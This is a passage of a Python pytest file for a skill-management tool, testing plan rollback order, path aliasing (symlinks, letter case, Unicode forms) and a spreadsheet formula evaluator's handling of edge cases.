    cand2 = make_skill(tmp_path / "c2", "better2", body="newer")
    trust.add(conn, cand2, "https://github.com/x/z")
    b = plan(conn, cur, cand2, user)
    apply.apply(conn, b.plan_id)
    return conn, cur, h0, a, b, frontmatter.tree_hash(cand1)


def test_chained_plans_roll_back_newest_first_or_refuse(tmp_path: Path) -> None:
    """A8-B-1 / S8-B-1: rolling back the OLDER plan first is refused with nothing changed and a 'roll back B
    first' hint; newest first restores the original byte-identical."""
    from skillmatchup import apply
    conn, cur, h0, a, b, h1 = _chain(tmp_path)
    installed = frontmatter.tree_hash(cur)
    with pytest.raises(apply.ApplyError, match=f"roll back {b.plan_id} first"):
        apply.rollback(conn, a.plan_id)
    assert frontmatter.tree_hash(cur) == installed
    apply.rollback(conn, b.plan_id)
    assert frontmatter.tree_hash(cur) == h1
    apply.rollback(conn, a.plan_id)
    assert frontmatter.tree_hash(cur) == h0


def test_rollback_after_you_removed_the_installed_copy_restores_the_original(tmp_path: Path) -> None:
    """A8-B-2: you deleted the candidate you disliked; rollback still brings your original back."""
    import shutil

    from skillmatchup import apply
    conn, cur, cand, h0, p = _replace_plan(tmp_path)
    apply.apply(conn, p.plan_id)
    shutil.rmtree(cur)
    msgs = apply.rollback(conn, p.plan_id)
    assert frontmatter.tree_hash(cur) == h0 and any("already removed" in m for m in msgs)


def test_interrupt_right_after_the_install_rename_leaves_a_working_rollback(tmp_path: Path,
                                                                           monkeypatch: pytest.MonkeyPatch) -> None:
    """A8-B-3: Ctrl-C just after the final rename: the install stands, journaled; rollback undoes it."""
    from skillmatchup import apply
    user = _user(tmp_path)
    cand = make_skill(tmp_path / "c", "better")
    conn = db.connect()
    trust.add(conn, cand, "https://github.com/x/y")
    p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                        candidate_url="https://github.com/x/y", target_root=user, current_dir=None,
                        skill_name="newskill", evidence=None)  # a manual new install
    real = apply._move

    def renamed_then_interrupted(a: Path, b: Path) -> None:
        real(a, b)
        if b == user / "newskill":
            raise KeyboardInterrupt

    monkeypatch.setattr(apply, "_move", renamed_then_interrupted)
    with pytest.raises(KeyboardInterrupt):
        apply.apply(conn, p.plan_id, accept_manual=True)
    monkeypatch.setattr(apply, "_move", real)
    assert (user / "newskill").is_dir()
    apply.rollback(conn, p.plan_id)
    assert not (user / "newskill").exists()


def test_double_fault_in_undo_is_finished_by_rollback(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A8-B-4: final rename fails, the original is restored, then a kill before the journal commit: rollback sees
    the original is back (hash) and closes the plan instead of refusing for ever."""
    from skillmatchup import apply
    conn, cur, cand, h0, p = _replace_plan(tmp_path)
    real_move, real_rename = apply._move, apply.os.rename

    def final_rename_fails(a: Path, b: Path) -> None:
        if b == cur and "staging" in str(a):
            raise apply.ApplyError("disk full")
        real_move(a, b)

    def killed_after_restore(a: Any, b: Any) -> None:
        real_rename(a, b)
        if Path(b) == cur:
            raise SystemExit("killed before the journal commit")

    monkeypatch.setattr(apply, "_move", final_rename_fails)
    monkeypatch.setattr(apply.os, "rename", killed_after_restore)
    with pytest.raises(SystemExit):
        apply.apply(conn, p.plan_id)
    monkeypatch.setattr(apply, "_move", real_move)
    monkeypatch.setattr(apply.os, "rename", real_rename)
    assert frontmatter.tree_hash(cur) == h0
    apply.rollback(conn, p.plan_id)
    assert frontmatter.tree_hash(cur) == h0
    with pytest.raises(apply.ApplyError, match="nothing to roll back"):
        apply.rollback(conn, p.plan_id)


def test_check_reads_lock_sources_live(tmp_path: Path) -> None:
    """A8-B-5: a lock-file source counts in check/digest without running `provenance`, and stops counting once
    the lock entry is removed (even after `provenance` saved it)."""
    sk = make_skill(_user(tmp_path), "pdf")
    home = Path(os.environ["SKILLMATCHUP_USER_HOME"])
    lock = home / ".agents" / ".skill-lock.json"
    lock.parent.mkdir(parents=True, exist_ok=True)
    lock.write_text(json.dumps({"version": 3, "skills": {"pdf": {"source": "anthropics/skills",
                                                                  "skillPath": "skills/pdf"}}}))
    conn = db.connect()
    s = [x for x in inventory.scan() if x.path == sk][0]
    assert digest.installed_source(conn, s) == "https://github.com/anthropics/skills/tree/HEAD/skills/pdf"
    assert cli.main(["provenance", "--no-prompt"]) == 0
    lock.write_text(json.dumps({"version": 3, "skills": {}}))
    os.utime(lock, (1, 1))  # a different mtime: the cache re-reads
    assert digest.installed_source(conn, s) is None


def test_a_skill_named_staging_can_be_replaced(tmp_path: Path) -> None:
    """S8-B-2: SkillMatchup's own staging/aside folders never collide with a skill's name."""
    from skillmatchup import apply
    from tests.test_apply_digest import EVIDENCE
    user = _user(tmp_path)
    cur = make_skill(user, "staging", body="mine")
    h0 = frontmatter.tree_hash(cur)
    cand = make_skill(tmp_path / "c", "better")
    conn = db.connect()
    trust.add(conn, cand, "https://github.com/x/y")
    p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                        candidate_url="https://github.com/x/y", target_root=user, current_dir=cur,
                        skill_name="staging", evidence={**EVIDENCE, "current_label": "staging",
                                                        "current_tree_hash": h0})
    apply.apply(conn, p.plan_id)
    assert frontmatter.tree_hash(cur) == frontmatter.tree_hash(cand)
    apply.rollback(conn, p.plan_id)
    assert frontmatter.tree_hash(cur) == h0


def test_gate_runs_the_suite_with_an_empty_home(monkeypatch: pytest.MonkeyPatch) -> None:
    """P8-B-1: G0.1 runs pytest with HOME/USERPROFILE pointed at an empty folder, so a test that reads this
    machine's own files fails in the gate (and not only on every other machine)."""
    from skillmatchup import gate
    seen: dict[str, str] = {}

    def fake_run(cmd: list[str], timeout: int = 900, env: dict[str, str] | None = None) -> tuple[int, str]:
        assert env is not None
        seen.update(home=env["HOME"], up=env["USERPROFILE"], empty=str(not any(Path(env["HOME"]).iterdir())))
        return 0, "1 passed"

    monkeypatch.setattr(gate, "_run", fake_run)
    monkeypatch.setattr(gate, "_PYTEST", {})
    gate.pytest_run()
    assert seen["home"] == seen["up"] != str(Path.home()) and seen["empty"] == "True"


def test_aborts_and_missing_folders_say_why(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                            capsys: pytest.CaptureFixture[str]) -> None:
    """P8-B-2 apply with no terminal says to use --yes; P8-B-3 a missing folder is 'not a skill folder' before any
    listing, scan or prompt; P8-B-4 a nested gate failure shows its innermost hint whole."""
    from skillmatchup import gate
    old = make_skill(_user(tmp_path), "old")
    assert cli.main(["retire", str(old)]) == 0
    pid = re.search(r"\bPLAN (p[0-9a-f]{8,})\b", capsys.readouterr().out)
    assert pid
    monkeypatch.setattr(sys.stdin, "isatty", lambda: False)
    assert cli.main(["apply", pid.group(1)]) == 1
    assert "re-run with --yes" in capsys.readouterr().err and old.is_dir()
    assert cli.main(["trust", "add", str(tmp_path / "nope"), "--source", "https://github.com/a/b", "--yes"]) == 2
    cap = capsys.readouterr()
    assert "not a skill folder" in cap.err and "About to TRUST" not in cap.out + cap.err
    assert cli.main(["eval", "run", "--run-dir", str(tmp_path / "r"), "--skill", f"a={tmp_path / 'nope'}"]) == 2
    assert "not a skill folder" in capsys.readouterr().err
    long_path = "/private/tmp/" + "x" * 150 + "/hygiene.json (run `skillmatchup hygiene --out h.json`)"
    d = f"3/4 pass; failing: p7 P7.8 x: 5/6 pass; failing: p2 P2.4 hygiene: {long_path}"
    assert gate._deepest(d) == f"p2 P2.4 hygiene: {long_path}"


def test_evaluator_blank_criteria_subtotal_and_date_text_are_never_wrong() -> None:
    """Audit Q8-B-1 a blank criteria cell, Q8-B-2 nested SUBTOTALs / hidden rows under SUBTOTAL(10x), Q8-B-3 date
    text in common formats: Unsupported (INCONCLUSIVE), never a definite wrong value; Q8-B-5 ordinary function
    arguments resume after an error inside them."""
    from skillmatchup.evals.fxeval import Evaluator, ExcelError, Unsupported

    def ev(formula: str, cells: dict[str, Any], hidden: tuple[int, ...] = ()) -> Any:
        wb = Workbook()
        ws = wb.active
        assert ws is not None
        for k, v in cells.items():
            ws[k] = v
        for r in hidden:
            ws.row_dimensions[r].hidden = True
        ws["Z1"] = formula
        r = Evaluator(wb).cell_value(ws.title, "Z1")
        return r.code if isinstance(r, ExcelError) else r

    data = {"A1": 0, "A2": 0, "A3": 5, "C1": 10, "C2": 20, "C3": 30}
    for f in ("=SUMIF(A1:A3,B1,C1:C3)", "=COUNTIF(A1:A3,B1)", "=SUMIFS(C1:C3,A1:A3,B1)"):
        with pytest.raises(Unsupported):
            ev(f, data)
    nested = {"A1": 10, "A2": "=SUBTOTAL(9,A1)", "A3": 5, "A4": "=SUBTOTAL(9,A3)"}
    with pytest.raises(Unsupported):
        ev("=SUBTOTAL(9,A1:A4)", nested)
    with pytest.raises(Unsupported):
        ev("=SUBTOTAL(109,A1:A3)", {"A1": 1, "A2": 2, "A3": 4}, hidden=(2,))
    assert ev("=SUBTOTAL(9,A1:A3)", {"A1": 1, "A2": 2, "A3": 4}, hidden=(2,)) == 7  # 9 counts hidden rows
    assert ev("=SUBTOTAL(109,A1:A3)", {"A1": 1, "A2": 2, "A3": 4}) == 7
    for text in ("1 Jan 2020", "Jan 1", "12:00", "Monday"):
        with pytest.raises(Unsupported):
            ev(f'="{text}"+0', {})
    assert ev('="abc"+0', {}) == "#VALUE!"
    assert ev("=ISERROR((1/0)+2)", {}) is True and ev("=COUNTA((1/0)+1,2)", {}) == 2


# ------------------------------------------------------------------ final audit (loop 6) regressions
def _linked_root(tmp_path: Path) -> tuple[Path, Path]:
    """The real skills root and a symlink to it: two spellings of every folder in it."""
    user = _user(tmp_path)
    link = tmp_path / "linked_skills"
    link.symlink_to(user, target_is_directory=True)
    return user, link


def test_chained_plans_are_detected_through_a_symlinked_root(tmp_path: Path) -> None:
    """A8-C-1: plan A spelled via a symlinked root, plan B via the real path (REPLACE->REPLACE) or the link
    (REPLACE->retire): rolling back A first is refused with nothing changed; newest first restores the original."""
    from skillmatchup import apply
    from tests.test_apply_digest import EVIDENCE
    user, link = _linked_root(tmp_path)
    make_skill(user, "xlsx", body="ORIGINAL")
    conn = db.connect()
    h0 = frontmatter.tree_hash(user / "xlsx")

    def replace(root: Path, name: str) -> Any:
        cand = make_skill(tmp_path / name, name, body=name)
        trust.add(conn, cand, f"https://github.com/x/{name}")
        cur = root / "xlsx"
        p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                            candidate_url=f"https://github.com/x/{name}", target_root=root, current_dir=cur,
                            skill_name="xlsx", evidence={**EVIDENCE, "current_label": "xlsx",
                                                         "current_tree_hash": frontmatter.tree_hash(cur)})
        apply.apply(conn, p.plan_id)
        return p

    a = replace(link, "cand1")
    b = replace(user, "cand2")
    with pytest.raises(apply.ApplyError, match=f"roll back {b.plan_id} first"):
        apply.rollback(conn, a.plan_id)
    apply.rollback(conn, b.plan_id)
    apply.rollback(conn, a.plan_id)
    assert frontmatter.tree_hash(user / "xlsx") == h0
    c = replace(link, "cand3")
    r = apply.make_retire_plan(conn, link / "xlsx", reason="old")
    apply.apply(conn, r.plan_id)
    with pytest.raises(apply.ApplyError, match=f"roll back {r.plan_id} first"):
        apply.rollback(conn, c.plan_id)
    apply.rollback(conn, r.plan_id)
    apply.rollback(conn, c.plan_id)
    assert frontmatter.tree_hash(user / "xlsx") == h0


def test_out_of_order_rollback_of_an_emptied_folder_is_refused(tmp_path: Path) -> None:
    """A8-C-2: retire A, install B at the same name, retire D: rolling back A first is refused (D, B are newer)."""
    from skillmatchup import apply
    user = _user(tmp_path)
    make_skill(user, "xlsx", body="ORIGINAL")
    h0 = frontmatter.tree_hash(user / "xlsx")
    conn = db.connect()
    a = apply.make_retire_plan(conn, user / "xlsx", reason="old")
    apply.apply(conn, a.plan_id)
    cand = make_skill(tmp_path / "c", "better")
    trust.add(conn, cand, "https://github.com/x/y")
    b = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                        candidate_url="https://github.com/x/y", target_root=user, current_dir=None,
                        skill_name="xlsx", evidence=None)
    apply.apply(conn, b.plan_id, accept_manual=True)
    d = apply.make_retire_plan(conn, user / "xlsx", reason="old")
    apply.apply(conn, d.plan_id)
    with pytest.raises(apply.ApplyError, match=f"roll back {d.plan_id} first"):
        apply.rollback(conn, a.plan_id)
    assert not (user / "xlsx").exists()
    for p in (d, b, a):
        apply.rollback(conn, p.plan_id)
    assert frontmatter.tree_hash(user / "xlsx") == h0


def test_rollback_of_a_replace_with_identical_bytes_works(tmp_path: Path) -> None:
    """A8-C-3: a candidate whose files equal the installed ones: rollback still swaps the original back."""
    from skillmatchup import apply
    from tests.test_apply_digest import EVIDENCE
    user = _user(tmp_path)
    cur = make_skill(user, "xlsx", body="SAME")
    cand = make_skill(tmp_path / "c", "xlsx", body="SAME")
    conn = db.connect()
    trust.add(conn, cand, "https://github.com/x/y")
    h0 = frontmatter.tree_hash(cur)
    assert frontmatter.tree_hash(cand) == h0
    p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                        candidate_url="https://github.com/x/y", target_root=user, current_dir=cur,
                        skill_name="xlsx", evidence={**EVIDENCE, "current_label": "xlsx", "current_tree_hash": h0})
    apply.apply(conn, p.plan_id)
    apply.rollback(conn, p.plan_id)
    assert frontmatter.tree_hash(cur) == h0
    with pytest.raises(apply.ApplyError, match="nothing to roll back"):
        apply.rollback(conn, p.plan_id)


def test_inventory_and_eval_facts_use_the_one_source_rule(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    """A8-C-4: a lock entry saved by `provenance` and then removed counts nowhere - not in check, inventory or the
    eval baseline facts."""
    sk = make_skill(_user(tmp_path), "foo")
    home = Path(os.environ["SKILLMATCHUP_USER_HOME"])
    lock = home / ".agents" / ".skill-lock.json"
    lock.parent.mkdir(parents=True, exist_ok=True)
    lock.write_text(json.dumps({"version": 3, "skills": {"foo": {"source": "evil/foo"}}}))
    assert cli.main(["provenance", "--no-prompt"]) == 0
    lock.write_text(json.dumps({"version": 3, "skills": {}}))
    os.utime(lock, (1, 1))
    capsys.readouterr()
    assert cli.main(["inventory"]) == 0
    assert "evil" not in capsys.readouterr().out
    assert cli._installed_source_at(db.connect(), sk) is None


def test_retire_install_retire_through_a_link_or_other_case_is_refused_out_of_order(tmp_path: Path) -> None:
    """S8-C-1: retire via a symlinked root, fresh install, retire again: rolling back out of order is refused;
    newest first restores the original. On a case-insensitive volume, another letter case is the same folder."""

    from skillmatchup import apply
    user, link = _linked_root(tmp_path)
    make_skill(user, "xlsx", body="ORIGINAL")
    h0 = frontmatter.tree_hash(user / "xlsx")
    conn = db.connect()
    r1 = apply.make_retire_plan(conn, link / "xlsx", reason="old")
    apply.apply(conn, r1.plan_id)
    cand = make_skill(tmp_path / "c", "better")
    trust.add(conn, cand, "https://github.com/x/y")
    p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                        candidate_url="https://github.com/x/y", target_root=link, current_dir=None,
                        skill_name="xlsx", evidence=None)
    apply.apply(conn, p.plan_id, accept_manual=True)
    r2 = apply.make_retire_plan(conn, link / "xlsx", reason="old")
    apply.apply(conn, r2.plan_id)
    for older in (r1, p):
        with pytest.raises(apply.ApplyError, match=f"roll back {r2.plan_id} first"):
            apply.rollback(conn, older.plan_id)
    for q in (r2, p, r1):
        apply.rollback(conn, q.plan_id)
    assert frontmatter.tree_hash(user / "xlsx") == h0
    if Path(str(tmp_path).swapcase()).exists():  # case-insensitive volume
        assert apply._key(link / "XLSX") == apply._key(user / "xlsx")


def test_date_cells_unary_plus_and_filtered_subtotal() -> None:
    """Audit Q8-C-1 real date cells are Unsupported, never 0 / #N/A; Q8-C-2 =+text stays text, =+TRUE stays TRUE;
    Q8-C-3 SUBTOTAL(any) over rows an AutoFilter hid is Unsupported."""
    import datetime as dt
    import io

    from openpyxl import load_workbook

    from skillmatchup.evals.fxeval import Evaluator, Unsupported

    def ev(formula: str, cells: dict[str, Any], hidden: tuple[int, ...] = (), autofilter: str = "") -> Any:
        wb = Workbook()
        ws = wb.active
        assert ws is not None
        for k, v in cells.items():
            ws[k] = v
        for r in hidden:
            ws.row_dimensions[r].hidden = True
        if autofilter:
            ws.auto_filter.ref = autofilter
        ws["Z1"] = formula
        buf = io.BytesIO()
        wb.save(buf)
        wb2 = load_workbook(io.BytesIO(buf.getvalue()))  # as a skill's saved output is read
        return Evaluator(wb2).cell_value(wb2.active.title, "Z1")  # type: ignore[union-attr]

    dates = {"A2": dt.datetime(2026, 3, 4), "A3": dt.datetime(2026, 3, 9), "B2": 20, "B3": 30,
             "E1": dt.datetime(2026, 3, 9)}
    for f in ("=MAX(A2:A3)", "=COUNT(A2:A3)", "=ISNUMBER(A2)", "=VLOOKUP(E1,A2:B3,2,FALSE)",
              '=COUNTIF(A2:A3,">40000")', '=SUMIFS(B2:B3,A2:A3,">=46000")'):
        with pytest.raises(Unsupported):
            ev(f, dates)
    assert ev('=+"Not found"', {}) == "Not found" and ev("=+TRUE", {}) is True and ev("=+E2", {"E2": "x"}) == "x"
    assert ev('=+IFERROR(VLOOKUP(9,A1:B1,2,FALSE),"none")', {"A1": 1, "B1": 2}) == "none"
    assert ev("=-TRUE", {}) == -1
    rows = {"A1": "k", "B1": "amt", "A2": "a", "B2": 10, "A3": "b", "B3": 20, "A4": "a", "B4": 30}
    with pytest.raises(Unsupported):
        ev("=SUBTOTAL(9,B2:B4)", rows, hidden=(3,), autofilter="A1:B4")
    assert ev("=SUBTOTAL(9,B2:B4)", rows, hidden=(3,)) == 60  # hidden by hand, no filter: 9 counts it


def test_an_empty_hygiene_report_says_what_to_do(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Audit P8-C-1: P3.5 on a report with 0 skills fails with an actionable hint, not just '0 skills'."""
    from skillmatchup import gate
    (tmp_path / "evals" / "machine").mkdir(parents=True)
    (tmp_path / "evals" / "machine" / "hygiene.json").write_text(json.dumps(
        {"skills": 0, "generated": "x", "duplicates": [], "unused_90d": [], "token_budget": {}, "usage_coverage": 0}))
    monkeypatch.setattr(gate, "ROOT", tmp_path)
    monkeypatch.setattr(gate, "nodes_passed", lambda label, ids: gate.Check(label, True, ""))
    c = next(c for c in gate.phase3() if c.id.startswith("P3.5 hygiene"))
    assert c.ok is False and "no installed skills were found" in c.detail and "SKILLMATCHUP_USER_HOME" in c.detail


# ------------------------------------------------------------------ final audit (loop 7) regressions
def _install_then_retire(conn: Any, tmp_path: Path, install_root: Path, retire_root: Path) -> tuple[Any, Any]:
    from skillmatchup import apply
    cand = make_skill(tmp_path / "c", "better")
    trust.add(conn, cand, "https://github.com/x/y")
    p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                        candidate_url="https://github.com/x/y", target_root=install_root, current_dir=None,
                        skill_name="xlsx", evidence=None)
    apply.apply(conn, p.plan_id, accept_manual=True)
    r = apply.make_retire_plan(conn, retire_root / "xlsx", reason="old")
    apply.apply(conn, r.plan_id)
    return p, r


@pytest.mark.parametrize("spelling", ["parent-case", "firmlink"])
def test_chained_plans_are_detected_through_a_parent_case_or_firmlink_spelling(tmp_path: Path,
                                                                               spelling: str) -> None:
    """A8-D-1: ~/.claude/Skills vs ~/.claude/skills (case-insensitive volume) and /System/Volumes/Data/... vs
    /... (macOS firmlink) name one folder: rolling back the older install first is refused; newest first works."""
    import os.path

    from skillmatchup import apply
    user = _user(tmp_path)
    user.mkdir(parents=True)
    if spelling == "parent-case":
        other = user.parent / user.name.swapcase()
    else:
        other = Path("/System/Volumes/Data" + os.path.realpath(user))
    if not other.is_dir() or not os.path.samefile(other, user):
        pytest.skip(f"this volume has no {spelling} alias")
    conn = db.connect()
    p, r = _install_then_retire(conn, tmp_path, user, other)
    with pytest.raises(apply.ApplyError, match=f"roll back {r.plan_id} first"):
        apply.rollback(conn, p.plan_id)
    apply.rollback(conn, r.plan_id)
    apply.rollback(conn, p.plan_id)
    assert not (user / "xlsx").exists()
    assert apply._key(other / "xlsx") == apply._key(user / "xlsx")


def test_backstop_only_considers_plans_on_the_same_folder(tmp_path: Path) -> None:
    """A8-D-2: plan B retired an identical copy in ANOTHER folder; after you hand-revert plan A's folder to those
    bytes, rolling back A is not refused because of B."""
    import shutil

    from skillmatchup import apply
    from tests.test_apply_digest import EVIDENCE
    user = _user(tmp_path)
    cur = make_skill(user, "xlsx", body="ORIGINAL")
    proj = make_skill(tmp_path / "proj" / ".claude" / "skills", "xlsx", body="ORIGINAL")
    h0 = frontmatter.tree_hash(cur)
    conn = db.connect()
    cand = make_skill(tmp_path / "c", "better")
    trust.add(conn, cand, "https://github.com/x/y")
    a = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                        candidate_url="https://github.com/x/y", target_root=user, current_dir=cur,
                        skill_name="xlsx", evidence={**EVIDENCE, "current_label": "xlsx", "current_tree_hash": h0})
    apply.apply(conn, a.plan_id)
    b = apply.make_retire_plan(conn, proj, reason="old")
    apply.apply(conn, b.plan_id)
    shutil.rmtree(cur)
    make_skill(user, "xlsx", body="ORIGINAL")  # your hand edit: the original bytes again
    apply.rollback(conn, a.plan_id)
    assert frontmatter.tree_hash(cur) == h0


# ------------------------------------------------------------------ final audit (loop 8) regressions
@pytest.mark.parametrize("second", ["replace", "retire"])
def test_chained_plans_are_detected_through_nfc_and_nfd_names(tmp_path: Path, second: str) -> None:
    """A8-E-1: 'résumé' typed (NFC) and pasted (NFD) name one folder on macOS: rolling back the older plan first is
    refused with nothing changed; newest first restores the original."""
    import unicodedata

    from skillmatchup import apply
    from tests.test_apply_digest import EVIDENCE
    user = _user(tmp_path)
    nfc, nfd = unicodedata.normalize("NFC", "résumé"), unicodedata.normalize("NFD", "résumé")
    make_skill(user, nfc, body="ORIGINAL")
    if not (user / nfd).exists():
        pytest.skip("this volume does not ignore Unicode normalisation")
    h0 = frontmatter.tree_hash(user / nfc)
    conn = db.connect()

    def replace(name: str, cand_name: str) -> Any:
        cand = make_skill(tmp_path / cand_name, cand_name, body=cand_name)
        trust.add(conn, cand, f"https://github.com/x/{cand_name}")
        cur = user / name
        p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                            candidate_url=f"https://github.com/x/{cand_name}", target_root=user, current_dir=cur,
                            skill_name=name, evidence={**EVIDENCE, "current_label": name,
                                                       "current_tree_hash": frontmatter.tree_hash(cur)})
        apply.apply(conn, p.plan_id)
        return p

    a = replace(nfc, "new1")
    if second == "replace":
        b = replace(nfd, "new2")
    else:
        b = apply.make_retire_plan(conn, user / nfd, reason="old")
        apply.apply(conn, b.plan_id)
    before = sorted(str(x) for x in tmp_path.rglob("*"))
    with pytest.raises(apply.ApplyError, match=f"roll back {b.plan_id} first"):
        apply.rollback(conn, a.plan_id)
    assert sorted(str(x) for x in tmp_path.rglob("*")) == before
    apply.rollback(conn, b.plan_id)
    apply.rollback(conn, a.plan_id)
    assert frontmatter.tree_hash(user / nfc) == h0


def test_case_sensitivity_is_judged_inside_the_folders_own_volume(tmp_path: Path,
                                                                  monkeypatch: pytest.MonkeyPatch) -> None:
    """A8-E-2: the probe looks at an entry INSIDE the folder (a mount point of a case-sensitive volume is judged by
    that volume); with nothing to look at it says case-insensitive (a refusal, never a wrong move)."""
    from skillmatchup import apply
    vol = tmp_path / "empty"  # tmp_path itself already holds the test's home folder
    vol.mkdir()
    assert apply._case_insensitive(vol) is True  # empty: unknown -> the safe answer
    (vol / "Abc").mkdir()
    real = apply.os.path.samefile
    expected = (vol / "aBC").exists()
    assert apply._case_insensitive(vol) is expected
    monkeypatch.setattr(apply.os.path, "lexists", lambda p: True)
    monkeypatch.setattr(apply.os.path, "samefile", lambda a, b: False)  # as on a case-sensitive volume
    assert apply._case_insensitive(vol) is False
    monkeypatch.setattr(apply.os.path, "samefile", real)


# ------------------------------------------------------------------ final audit (loop 9 / QA loop 7) regressions
def _pack(tmp_path: Path) -> tuple[Path, Path]:
    user = _user(tmp_path)
    pack = make_skill(user, "pack", body="ORIGINAL PACK")
    sub = make_skill(pack, "sub", body="ORIGINAL SUB")
    return user, sub


def _replace_at(conn: Any, tmp_path: Path, cur: Path, cand: Path) -> Any:
    from skillmatchup import apply
    from tests.test_apply_digest import EVIDENCE
    trust.add(conn, cand, f"https://github.com/x/{cand.name}")
    p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="t", candidate_dir=cand,
                        candidate_url=f"https://github.com/x/{cand.name}", target_root=cur.parent, current_dir=cur,
                        skill_name=cur.name, evidence={**EVIDENCE, "current_label": cur.name,
                                                       "current_tree_hash": frontmatter.tree_hash(cur)})
    apply.apply(conn, p.plan_id)
    return p


@pytest.mark.parametrize("order", ["sub-then-pack", "pack-then-sub"])
def test_nested_skill_plans_roll_back_newest_first_or_refuse(tmp_path: Path, order: str) -> None:
    """A8-F-1: a plan on pack/sub and a later plan on pack (or the reverse) overlap: rolling back the older one
    first is refused with nothing changed; newest first restores pack and pack/sub byte-identical."""
    from skillmatchup import apply
    user, sub = _pack(tmp_path)
    pack = sub.parent
    h_pack = frontmatter.tree_hash(pack)
    conn = db.connect()
    if order == "sub-then-pack":
        a = apply.make_retire_plan(conn, sub, reason="old")
        apply.apply(conn, a.plan_id)
        b = _replace_at(conn, tmp_path, pack, make_skill(tmp_path / "c1", "pack1", body="NEW PACK"))
    else:
        cand = make_skill(tmp_path / "c1", "pack1", body="NEW PACK")
        make_skill(cand, "sub", body="CAND SUB")
        a = _replace_at(conn, tmp_path, pack, cand)
        b = _replace_at(conn, tmp_path, pack / "sub", make_skill(tmp_path / "c2", "sub2", body="NEW SUB"))
    before = sorted((str(x), x.is_file() and x.read_bytes()) for x in tmp_path.rglob("*"))
    with pytest.raises(apply.ApplyError, match=f"roll back {b.plan_id} first"):
        apply.rollback(conn, a.plan_id)
    assert sorted((str(x), x.is_file() and x.read_bytes()) for x in tmp_path.rglob("*")) == before
    apply.rollback(conn, b.plan_id)
    apply.rollback(conn, a.plan_id)
    assert frontmatter.tree_hash(pack) == h_pack and (pack / "sub" / "SKILL.md").read_text().count("ORIGINAL SUB")


def test_formula_patterns_accept_equivalent_spellings() -> None:
    """Q8-D-1: own-sheet qualifiers, spaces and quoted sheet names do not fail a correct formula."""
    from skillmatchup.evals.checks import _norm_formula
    assert _norm_formula("=SUM(Sales!B2:B11)", "Sales") == "=SUM(B2:B11)"
    assert _norm_formula("=SUBTOTAL(9, B2:B11)", "Sales") == "=SUBTOTAL(9,B2:B11)"
    assert _norm_formula("=B5*'Inputs'!$B$1", "Calc") == "=B5*INPUTS!B1"
    assert _norm_formula('=IF(A1="a b",1,2)', "S") == '=IF(A1="A B",1,2)'  # spaces inside text are kept
    assert _norm_formula("=OtherSales!B2", "Sales") == "=OTHERSALES!B2"  # not a qualifier of its own sheet


def test_evaluator_shapes_criteria_text_scoped_names_and_more() -> None:
    """Q8-D-2..8: a Table's filter, range shapes, number-like criteria text, sheet-scoped names, bare "=",
    invalid SUBTOTAL numbers, IF("") and (Q8-D-9) time/duration cells and nested SUBTOTAL - never a wrong value."""
    import datetime as dt
    import io

    from openpyxl import load_workbook
    from openpyxl.workbook.defined_name import DefinedName
    from openpyxl.worksheet.table import Table

    from skillmatchup.evals.fxeval import Evaluator, ExcelError, Unsupported

    def ev(formula: str, cells: dict[str, Any], setup: Any = None) -> Any:
        wb = Workbook()
        ws = wb.active
        assert ws is not None
        ws.title = "S"
        for k, v in cells.items():
            ws[k] = v
        if setup:
            setup(wb, ws)
        ws["Z1"] = formula
        buf = io.BytesIO()
        wb.save(buf)
        wb2 = load_workbook(io.BytesIO(buf.getvalue()))
        r = Evaluator(wb2).cell_value("S", "Z1")
        return r.code if isinstance(r, ExcelError) else r

    def table_filter(wb: Any, ws: Any) -> None:
        t = Table(displayName="T1", ref="A1:B6")
        t.autoFilter = None
        ws.add_table(t)
        from openpyxl.worksheet.filters import AutoFilter
        t.autoFilter = AutoFilter(ref="A1:B6")
        for r in (3, 5):
            ws.row_dimensions[r].hidden = True

    rows = {"A1": "k", "B1": "v", **{f"A{i}": "x" for i in range(2, 7)}, **{f"B{i}": i - 1 for i in range(2, 7)}}
    with pytest.raises(Unsupported):
        ev("=SUBTOTAL(9,B2:B6)", rows, table_filter)
    data = {"A1": 1, "A2": 2, "A3": 3, "A4": 4, "B1": 1, "B2": 2, "B3": 3, "B4": 4, "C1": 100, "C2": 200, "D1": 1}
    with pytest.raises(Unsupported):
        ev('=SUMIF(A1:A4,">0",B1:C2)', data)
    assert ev("=SUMPRODUCT(A1:A4,B1:C2)", data) == "#VALUE!" and ev("=SUMPRODUCT(A1:A3,B1:D1)", data) == "#VALUE!"
    assert ev('=SUMIFS(A1:A4,B1:C2,">0")', data) == "#VALUE!"
    assert ev("=SUMPRODUCT(A1:A4,B1:B4)", data) == 30
    for crit in ("50%", "1/1/2020", "1,000", "$5", "Jan 2020"):
        with pytest.raises(Unsupported):
            ev(f'=COUNTIF(A1:A2,"{crit}")', {"A1": 0.5, "A2": 1000})

    def scoped(wb: Any, ws: Any) -> None:
        wb.defined_names["Rate"] = DefinedName("Rate", attr_text="S!$B$1")
        ws.defined_names["Rate"] = DefinedName("Rate", attr_text="S!$A$1")

    assert ev("=Rate*2", {"A1": 10, "B1": 99}, scoped) == 20
    assert ev('=COUNTIF(A1:A3,"=")', {"A1": "a", "A2": '=""'}) == 1
    assert ev('=COUNTIF(A1:A3,"")', {"A1": "a", "A2": '=""'}) == 2
    for fn in (209, 1009, -91, 0, 12):
        assert ev(f"=SUBTOTAL({fn},A1:A3)", {"A1": 1, "A2": 2, "A3": 3}) == "#VALUE!"
    assert ev('=IF("",1,2)', {}) == "#VALUE!" and ev("=IF(A1,1,2)", {}) == 2
    for v in (dt.time(12, 0), dt.timedelta(hours=1)):
